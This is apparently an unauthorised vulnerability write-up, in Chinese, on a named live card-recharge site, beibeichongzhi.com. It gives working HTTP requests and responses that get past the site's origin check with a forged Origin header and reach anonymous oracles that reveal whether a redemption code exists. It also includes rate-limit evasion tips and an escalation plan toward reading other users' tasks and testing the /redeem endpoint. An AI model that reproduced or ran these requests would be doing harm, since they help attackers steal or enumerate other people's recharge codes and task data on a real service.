# beibeichongzhi.com /api/card-recharge 读取面：零鉴权 + 可伪造 Origin 越门 + 三套存在性 oracle

## 一句话结论

`POST /api/card-recharge/{check-account,invoice,match,channel3/status}` 与 `GET /api/card-recharge/task`
在**零 Cookie / 零 Bearer / 零 API-Key** 下，仅凭一个可任意伪造的 `Origin: https://<host>`（或 `Referer`）
即穿过「来源门」进入业务层。来源门不是鉴权：同一请求去掉该头 403、加上即 404，与调用者身份无关。

- `/task`：对任意非空 taskId **零形态校验**直达任务存储查询，且请求体/查询串不含任何身份字段
  ⇒ **构造上无归属绑定，持 taskId 即可跨用户读任务态**（前端每 5s 轮询并把返回 data 渲染进任务面板）。
- `invoice(cdk)` / `channel3/status(cardKey)` / `match(code)`：各自一套「格式门 + 真实查库」两态分叉，
  构成**三个互相独立**的匿名存在性 oracle。

## 前置条件

1. 目标 443 可达（Cloudflare 前置亦可）。
2. 零账号、零 Cookie、零 Bearer、零 API-Key、零验证码。
3. 一个可伪造的请求头：`Origin` 或 `Referer` 精确等于站点自身 origin（含 scheme，硬编码单域）。
4. `curl --noproxy '*'` 直连（走记录/企业代理会改写响应或 TLS 中断，是本类目标第一假阴性来源）。
5. 串行 ≥1.7s；实测第 11 发触发 IP + 15 分钟窗口限流。
6. 只投自造值；不投真实或疑似真实的 CDK；不调 `/redeem` 等写面。

## 0) 基线：证明来源门真实存在，且只认客户端头

```http
GET /api/card-recharge/task?taskId=0 HTTP/2
Host: <HOST>
Accept: */*
```
```http
HTTP/2 403, 57B
{"error":"请求来源异常，请刷新页面后重试"}
```

```http
GET /api/card-recharge/task?taskId=0 HTTP/2
Host: <HOST>
Origin: https://<HOST>
Accept: */*
```
```http
HTTP/2 404, 36B
{"error":"未找到该充值任务"}
```

⇒ 同一请求只因多了一个可自造的头，就从 403 变 404：**来源校验可伪造，且不是身份校验**。

## 1) /task：无形态门 + 无归属绑定

| 输入 | 结果 |
|---|---|
| `taskId=0` / `1` / `a` | 404 36B `{"error":"未找到该充值任务"}` |
| 32 位 hex、标准 UUID、`task_zz…`、`<uuid>'--` | 同上，**全部同字节、md5 `cfec50ef4e81`** |
| taskId 缺失 / 空 / `taskId[]=0` | 400 36B `{"error":"任务编号不能为空"}` |
| `POST` 同路径（body 带 taskId / task_id） | 405 0B |

判据：非空即放行、无任何格式约束；且整个请求不携带 userID/token/session 等身份字段
⇒ 服务端只能按 taskId 查存储，没有可用来做归属校验的输入。

**阴性对照（必须做，防把 Next.js 兜底 404 当 handler）**

```http
GET /api/card-recharge/taskx HTTP/2
Host: <HOST>
Origin: https://<HOST>
```
```http
HTTP/2 404, 16593B, text/html, md5 0a50d59933fa（Next.js 兜底）
```
⇒ 36B 的 JSON 404 是 handler 真实返回，说明路由存在、逻辑真的被执行到了存储查询层。

## 2) oracle A —— invoice

```http
POST /api/card-recharge/invoice
Origin: https://<HOST>
Content-Type: application/json

{"cdk":"ABC"}
```
```http
HTTP/2 400, 85B
{"code":"INVALID_CDK_FORMAT","error":"CDK 格式错误","message":"CDK 格式错误"}
```

```http
{"cdk":"bbc12345678-1234-1234-1234-123456789012"}
```
```http
HTTP/2 404, 74B
{"code":"CDK_NOT_FOUND","error":"CDK 不存在","message":"CDK 不存在"}
```

格式门：`bbc|bbg|bbt` + 8 位字母数字 + `-` + UUID(8-4-4-4-12)。
400 是本地正则拒绝（未查库）、404 是格式合法后真实查库无记录 ⇒ 两态可分 = oracle。

## 3) oracle B —— channel3/status（第二个独立命名空间）

```http
POST /api/card-recharge/channel3/status
Origin: https://<HOST>
Content-Type: application/json

{"cardKey":"bbg12345678-1234-1234-1234-123456789012"}
```
```http
HTTP/2 400, 117B
{"code":"CARD_INVALID", ...}
```

```http
{"cardKey":"bb-plus-0000-0000-A0A4"}
```
```http
HTTP/2 404, 125B
{"code":"CARD_NOT_FOUND","data":null,"error":"未找到该充值订单","success":false}
```

注意：该面**只认 `bb-*` 族**（如 `bb-plus-…`），与 invoice 的 `bbc/bbg/bbt+UUID` 是两套互不通用的
命名空间，覆盖的凭证空间互补。

## 4) oracle C —— match（下界极宽，命中即泄露归属）

```http
POST /api/card-recharge/match
Origin: https://<HOST>
Content-Type: application/json

{"code":"ab"}
```
```http
HTTP/2 400, 33B
{"error":"兑换凭证格式不正确"}
```

```http
{"code":"abcd"}
```
```http
HTTP/2 404, 57B
{"error":"未识别到可用兑换凭证，请检查后重试"}
```

格式门只有 4 字符下界（远宽于同族其它接口）；过门后进入识别/映射层。
命中态返回 `{success, path}`，可泄露该卡对应的品牌/套餐归属。

## 5) check-account：本地门只判非空，通过即转发上游

```http
POST /api/card-recharge/check-account
Origin: https://<HOST>
Content-Type: application/json

{"accessToken":"<自造 JWT>"}
```
```http
HTTP/2 502, 16B, text/plain
error code: 502
(server: cloudflare)
```

```http
{"sessionJson":"ZZNOTREALTOKEN"}     → 同样 502/16B
{"session_json":"..."} / {"token":"..."} / {"accountId":"..."} → 400 59B
{"error":"请粘贴 ChatGPT Session JSON 或 access_token"}
```

判据：只要命中正确字段名且非空即被转发到上游账号校验服务（502 是上游失败，不是本地拒绝）；
说明该 handler 的准入条件只是「请求体里有这个键」。

## 判据链（缺一不可）

1. 无 Origin → 403/57B；加 Origin → 业务 JSON（403 到 404/400 的可复现跃迁）；
2. `/task` 多形态 taskId 全部同字节 404，且请求无身份字段；
3. `/taskx` 为 16593B HTML 兜底，证明业务 404 来自 handler；
4. 三套 oracle 各自的「格式错 400」与「格式合法查无 404」稳定分叉（status/code/字节数三重可辨）；
5. 全程零 Cookie / 零 Authorization / 零签名。

## 影响边界（不超卖）

- 已证实：身份边界为零（读取面不绑定调用者）、匿名可单请求标定「某码是否被系统识别/存在」、
  check-account 可作为上游账号校验的匿名代理口。
- 未证实：未持有真实 taskId、未命中任何真实兑换凭证，故**不主张**已读取他人订单/用户库数据，
  也不主张可直接兑换或提现。
- 升级路径：先取得一个真实 taskId（前端轮询/历史日志/分享链接）验证跨用户读任务态；
  或命中一枚真实 CDK 后用 oracle 判定其 used/unused，再评估 `/redeem` 写面。